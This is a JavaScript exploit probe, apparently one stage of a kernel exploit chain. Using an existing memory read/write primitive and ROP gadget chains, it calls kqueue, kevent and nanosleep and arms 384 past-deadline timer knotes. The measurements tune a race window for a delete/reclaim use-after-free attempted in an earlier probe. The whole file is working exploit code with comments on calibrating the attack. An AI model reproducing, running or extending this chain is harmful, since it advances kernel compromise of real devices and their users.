// probe136 — EVFILT -15 past-deadline arm: measure the natural taskqueue
// backlog (safe calibration, no delete, no reclaim).
//
// probe135 (past-deadline burst + GET ticklers + delete/reclaim sweep) ran to
// completion but the oracle GET returned 0.  Before tuning the sweep, find out
// whether the burst creates any backlog at all:
//
//   tA -> arm 384 decoy -15 knotes with tv_sec = -1 (deadline in the past)
//   tB -> non-blocking GET(Kd, nevents=384) = n1  (decoy tasks already run)
//   tC -> GET again                          = n2
//   tD -> 5 ms sleep   -> GET                = n3
//        50 ms sleep   -> GET                = n4
//        200 ms sleep  -> GET                = n5   (n1..n5 should sum to 384
//                                                    if the timers fire at all)
//
// A GET only returns one-shot knotes that are already active, i.e. whose
// expiry task has finished with the hook, so this frees nothing that is still
// queued.  No victim, no delete, no reclaim: the only risk is the known
// worker post-call on a just-activated task (same tiny window the GET
// ticklers already carry).
//
// Reading the result:
//   tB - tA            = arm duration for 384 attaches.
//   n1 == 384          = worker kept up with the timer thread; no natural
//                        backlog, probe135 needs a stronger drain lever.
//   n1 << 384          = backlog exists; probe135's miss is in the
//                        delete/reclaim side, not the timing.
//   sum(n1..n5) == 0   = past-deadline timers never fired (ts semantics wrong).
//   n5 > 0 at ~255 ms  = the drain is deep enough that probe135's 50 ms oracle
//                        GET was simply too early; raise that sleep.
const P136_NDEC = 384;
const P136_ID0 = 0x1000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETTIMEOFDAY = S(0x1d930);
  const NANOSLEEP_RAX = 240;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const tsPast = m(16);
  write64(tsPast + 0, -1);
  write64(tsPast + 8, 0);
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep5 = m(16);
  write64(tsSleep5 + 0, 0);
  write64(tsSleep5 + 8, 5000000); // 5 ms
  const tsSleep50 = m(16);
  write64(tsSleep50 + 0, 0);
  write64(tsSleep50 + 8, 50000000); // 50 ms
  const tsSleep200 = m(16);
  write64(tsSleep200 + 0, 0);
  write64(tsSleep200 + 8, 200000000); // 200 ms

  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const decCh = m(P136_NDEC * 0x20);
  for (let i = 0; i < P136_NDEC; i++) chAt(decCh, i, P136_ID0 + i, -15, 0x1 | 0x10, 0, tsPast, 0);

  const evbuf = m(P136_NDEC * 0x20);
  const tvA = m(16);
  const tvB = m(16);
  const tvC = m(16);
  const tvD = m(16);
  const tvE = m(16);
  const tvF = m(16);
  const tvG = m(16);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  const timeAt = (buf, tag) => {
    calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'r' + tag });
    calls.push({ raw: [t.pop_rdi, buf, t.pop_rsi, 0, GETTIMEOFDAY], tag });
  };
  const getAt = (tag) => {
    const slot = nextSlot();
    calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'r' + tag });
    calls.push({
      raw: [
        t.pop_rsi, 0,
        t.pop_rdx, 0,
        t.pop_rcx, evbuf,
        t.pop_r8, P136_NDEC,
        t.pop_r9, tsZero,
        KEVENT,
        t.pop_rdi, slot, t.store_rax,
      ],
      tag,
    });
  };

  timeAt(tvA, 'tvA');

  // rdi = Kd was clobbered by tvA; re-set before the arm.
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rArm' });
  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P136_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });

  timeAt(tvB, 'tvB');
  getAt('n1');
  timeAt(tvC, 'tvC');
  getAt('n2');
  timeAt(tvD, 'tvD');

  calls.push({
    raw: [t.pop_rax, NANOSLEEP_RAX, t.pop_rdi, tsSleep5, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep5',
  });

  timeAt(tvE, 'tvE');
  getAt('n3');

  // Long tail: if the drain is much slower than 5 ms, n4/n5 catch the rest.
  calls.push({
    raw: [t.pop_rax, NANOSLEEP_RAX, t.pop_rdi, tsSleep50, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep50',
  });
  timeAt(tvF, 'tvF');
  getAt('n4');

  calls.push({
    raw: [t.pop_rax, NANOSLEEP_RAX, t.pop_rdi, tsSleep200, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep200',
  });
  timeAt(tvG, 'tvG');
  getAt('n5');

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'tvA', addr: tvA, length: 16 },
    { tag: 'tvB', addr: tvB, length: 16 },
    { tag: 'tvC', addr: tvC, length: 16 },
    { tag: 'tvD', addr: tvD, length: 16 },
    { tag: 'tvE', addr: tvE, length: 16 },
    { tag: 'tvF', addr: tvF, length: 16 },
    { tag: 'tvG', addr: tvG, length: 16 },
  ];
  return calls;
}
